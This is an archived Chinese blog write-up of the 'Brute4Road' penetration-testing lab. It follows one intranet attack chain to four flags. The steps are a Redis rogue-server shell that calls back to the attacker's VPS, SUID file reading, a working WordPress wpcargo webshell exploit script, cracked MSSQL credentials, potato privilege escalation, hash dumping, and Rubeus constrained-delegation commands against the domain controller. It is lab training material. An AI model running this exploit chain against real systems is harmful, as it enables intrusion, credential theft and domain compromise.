---
title: 春秋云境 Brute4Road
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/chunqiuBrute4Road.html
published_at: '2024-08-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 笔记
- 渗透
summary: 整理的笔记
license: 版权归原作者所有
content_hash: sha256:b66673cf484dedeb5bc1c9d0d770ea7816563ca9303bb687c0d4e285f13dd9ba
---

> **原文标题**：春秋云境 Brute4Road
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/chunqiuBrute4Road.html>
> **发布日期**：2024-08-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## flag01

```bash
39.99.146.22:21 open
39.99.146.22:6379 open
[*] alive ports len is: 2
start vulscan
[+] ftp 39.99.146.22:21:anonymous
   [->]pub
[+] Redis 39.99.146.22:6379 unauthorized file:/usr/local/redis/db/dump.rdb
```

扫的不全，但是主要的扫出来就行了，redis的未授权访问，利用已知脚本可以直接拿shell

```bash
python3 redis-rogue-server.py --rhost 目标ip --lhost vpsip
```

可以使用CS上线做持久化

```bash
find / -perm -u=s -type f 2>/dev/null

/usr/sbin/pam_timestamp_check
/usr/sbin/usernetctl
/usr/sbin/unix_chkpwd
/usr/bin/at
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chage
/usr/bin/base64
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/bin/crontab
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/pkexec
/usr/libexec/dbus-1/dbus-daemon-launch-helper
/usr/lib/polkit-1/polkit-agent-helper-1
```

suid权限，使用base64读取flag

```bash
base64 '/home/redis/flag/flag01' | base64 --decode
```

## flag02

扫内网，搭代理

```bash
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.22.2.7  netmask 255.255.0.0  broadcast 172.22.255.255
        inet6 fe80::216:3eff:fe04:2374  prefixlen 64  scopeid 0x20<link>
        ether 00:16:3e:04:23:74  txqueuelen 1000  (Ethernet)
        RX packets 125541  bytes 165100176 (157.4 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 67835  bytes 17702141 (16.8 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

```bash
./fs -h 172.22.2.1/24 -o result.txt

172.22.2.3:139 open
172.22.2.18:139 open
172.22.2.34:139 open
172.22.2.16:139 open
172.22.2.34:135 open
172.22.2.3:135 open
172.22.2.16:135 open
172.22.2.16:80 open
172.22.2.18:80 open
172.22.2.18:22 open
172.22.2.7:80 open
172.22.2.7:22 open
172.22.2.7:21 open
172.22.2.3:445 open
172.22.2.3:88 open
172.22.2.7:6379 open
172.22.2.16:1433 open
172.22.2.16:445 open
172.22.2.34:445 open
172.22.2.18:445 open
[*] NetInfo:
[*]172.22.2.34
   [->]CLIENT01
   [->]172.22.2.34
[*] NetInfo:
[*]172.22.2.16
   [->]MSSQLSERVER
   [->]172.22.2.16
[*] NetInfo:
[*]172.22.2.3
   [->]DC
   [->]172.22.2.3
[*] NetBios: 172.22.2.34     XIAORANG\CLIENT01
[*] NetBios: 172.22.2.16     MSSQLSERVER.xiaorang.lab            Windows Server 2016 Datacenter 14393
[*] WebTitle: http://172.22.2.7         code:200 len:4833   title:Welcome to CentOS
[*] NetBios: 172.22.2.18     WORKGROUP\UBUNTU-WEB02
[*] WebTitle: http://172.22.2.16        code:404 len:315    title:Not Found
[*] 172.22.2.3  (Windows Server 2016 Datacenter 14393)
[+] ftp://172.22.2.7:21:anonymous
   [->]pub
[*] 172.22.2.16  (Windows Server 2016 Datacenter 14393)
[*] NetBios: 172.22.2.3      [+]DC DC.xiaorang.lab               Windows Server 2016 Datacenter 14393
[*] WebTitle: http://172.22.2.18        code:200 len:57738  title:又一个WordPress站点
```

发现存在一个wordpress站点，wpscan先扫一波

```bash
proxychains4 wpscan --url http://172.22.2.18
```

![image-20240820192138530](./images/01.webp)

利用插件漏洞上传shell，拿到18的shell

```python
import sys

import binascii

import requests

# This is a magic string that when treated as pixels and compressed using the png

# algorithm, will cause <?=$_GET[1]($_POST[2]);?> to be written to the png file

payload = '2f49cf97546f2c24152b216712546f112e29152b1967226b6f5f50'

def encode_character_code(c: int):

    return '{:08b}'.format(c).replace('0', 'x')

text = ''.join([encode_character_code(c) for c in binascii.unhexlify(payload)])[1:]

destination_url = 'http://172.22.2.18/'

cmd = 'whoami'

# With 1/11 scale, '1's will be encoded as single white pixels, 'x's as single black pixels.

requests.get(

    f"{destination_url}wp-content/plugins/wpcargo/includes/barcode.php?text={text}&sizefactor=.090909090909&size=1&filepath=/var/www/html/webshell.php"

)

# We have uploaded a webshell - now let's use it to execute a command.

print(requests.post(

    f"{destination_url}webshell.php?1=system", data={"2": cmd}

).content.decode('ascii', 'ignore'))
```

![image-20240820192358985](C:%5CUsers%5C21619%5CAppData%5CRoaming%5CTypora%5Ctypora-user-images%5Cimage-20240820192358985.png)

在wp-config.php中可以找到数据库的账号密码

```bash
wpuser/WpuserEha8Fgj9
```

![image-20240820192546293](./images/02.webp)

连接成功后可以拿到第二个flag

## flag03

在数据库中的something可以发现一些密码，利用爆破工具尝试爆破16的MSSQLSERVER的密码，这里注意密码前面有空格，需要去掉

![image-20240820193024753](./images/03.webp)

这里爆破出了一个密码，这里的sa的sqlserver的默认密码

```bash
172.22.2.16
sa/ElGNkOiC
```

继续上MDUT结合土豆提权拿权限

```bash
C:/Users/Public/sweetpotato.exe -a "whoami"
```

![image-20240820193253034](./images/04.webp)

```moonscript
type C:\users\administrator\flag\flag03.txt
```

## flag04

做一下权限维持，上bloodhound做一下信息收集

![image-20240820194545079](./images/05.webp)

发现这里有约束性委派，所以可以通过MSSQL直接打DC，先抓一下机器账户的哈希

```bash
* Username : MSSQLSERVER$
* Domain   : XIAORANG
* NTLM     : d34af3aa004fa2c45e4ea2b59dde8fbc
* SHA1     : 709101e5535f4c2e0ca6110a14e0808823d456c4
```

申请TGT，这里如果没有反应可能是net版本的问题，换个版本就好了

```bash
.\Rubeus.exe asktgt /user:MSSQLSERVER$ /rc4:d34af3aa004fa2c45e4ea2b59dde8fbc /domain:xiaorang.lab /dc:DC.xiaorang.lab /nowrap > 1.txt
```

会得到base64编码的TGT票据，利用Rubeus导入票据

```bash
Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:CIFS/DC.xiaorang.lab /dc:DC.xiaorang.lab /ptt /ticket:doIFmjCCBZagAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoQ4bDFhJQU9SQU5HLkxBQqIhMB+gAwIBAqEYMBYbBmtyYnRndBsMeGlhb3JhbmcubGFio4IEYzCCBF+gAwIBEqEDAgECooIEUQSCBE2+JPpiQWUoycaAOhzt/cLi5VNZB3R8q2w/HLTT9EYl6QdDtUsfWSHjiRigaaUsKwim5ja35sfxACBN+tRXIcfnd+bj56os0h3hRrLa6UuDcdwCkdzgvG3CC1v325hkcwgP/r1XQgFfFh2htmhIYCyHwOuucjsmTCZYxof2WklddBmGeITjGFSbcKTtWLLDtds4SUC+aSf4XLG7Z7z5ALA9Sn5lhQV77iaaz66wyb+bZbu3CRNE3hFX/garqf84kiUH/xNlpCf/pYHNGMsw7h7475q4txGiiB/izgjVANaatIe1bCdQbdzfqKKp8MM/YckOCy3q3o1WiE3ERcNCvA1uoeCTbPJVYl8YwUjTrZ5eBgmIfeXtpKa6gGW0YCnoncYK759iDdCEEEBRXKzyZ1M66zIt3/4ulINHgwlfokKp6mEcVXStRH3WA3nC7q+ZWJfZt590dXrBj+jjvGf8SbNj4QldPE5ny6jOLIsO021nGp/6rDvLWjxrq/5U3mb2feI1lass33bnDscxGpf90uB7HovWSl6Tb3P3+hOLwTm7UFWq7LAb81qee7Szr+sBqsBlV5LxlAufVFflW1fosdm8BWE6DRUxvUfIqOGzq/A20ho2ji8QncD1pThrn5JW4mgBfeCYxzoSbIdAv91Cj2PPiEMod8/NoTRA6/Ak29dy2oBVg8Xz7oJRrkNuoX6cIuPzqTdMAa9HQtdaAJVQApoWZBMBlw2RLB7Fbj6viWh3HE1NuN1DRMEaS1BZAJssNSi0kIDs3dnz74kCNmGPifVicAq609KQ1LnFXSzako/jronPqX9c7xubgz3REEm2ZI/9MW4Fi3APmnCtnTp1JkfRoB1nmZzLskiiJqFELBwR8oinohYYzzxkrnjzgiT3Py1rFO4eJl8cYmZCqksPN9EOLI5TEFBIYVrFo04mVVhU0LwRj26iM+z2t/K2Jws+zSIHxIfug5pCSO64M73DnjsieMfb7Cg+fwUvX9u8xVqr+3lKfdXPQb9me287ASnBvRZUnWYOXCUeDrtomy6bZ6ggzu26w1hWWorifQ/ZyTJRTnKcTUCYvmnFXOid0n5YxW/zhrmS9EI3okvw43niRxxWz9B4fc2dr6IYk+ayazynK7jm2rRK0b0H1B1qeMdiB6mfvsvXS5k1ud72stVdHdXDzztjuzQsickbRtMauHu03ciOfIs3othGVUL8FXuZEV1M9c9eMOIHvELm27EDovcxGCz4sCreYOeHcUyBIeO+5nP3ZLzxzUZZHGZDQb8BglRxiO8fg0gbu0eIU5d8aYGF8vipfVYeR7Pk/udiDwpl5GyQkZRuO9d1eHUB9NMNWk3l3nw8s/z7PVmxq/ywZ+/bFg4LUyl8JFBLye1B+nCkp0w0aBtMtWhXGe1oggdS564mK0cljgWPkUtVIc8zB/aDTyslIZdgo0uOnKto+icg3m6BE5n+Kc8d9/7n4Y+jgdowgdegAwIBAKKBzwSBzH2ByTCBxqCBwzCBwDCBvaAbMBmgAwIBF6ESBBCVFuYElDQrgYncIua6XrLyoQ4bDFhJQU9SQU5HLkxBQqIZMBegAwIBAaEQMA4bDE1TU1FMU0VSVkVSJKMHAwUAQOEAAKURGA8yMDI0MDgyMDExNTk0MFqmERgPMjAyNDA4MjAyMTU5NDBapxEYDzIwMjQwODI3MTE1OTQwWqgOGwxYSUFPUkFORy5MQUKpITAfoAMCAQKhGDAWGwZrcmJ0Z3QbDHhpYW9yYW5nLmxhYg==
```

导入后即可和DC通讯

```bash
type \\DC.xiaorang.lab\c$\users\administrator\flag\flag04.txt
```
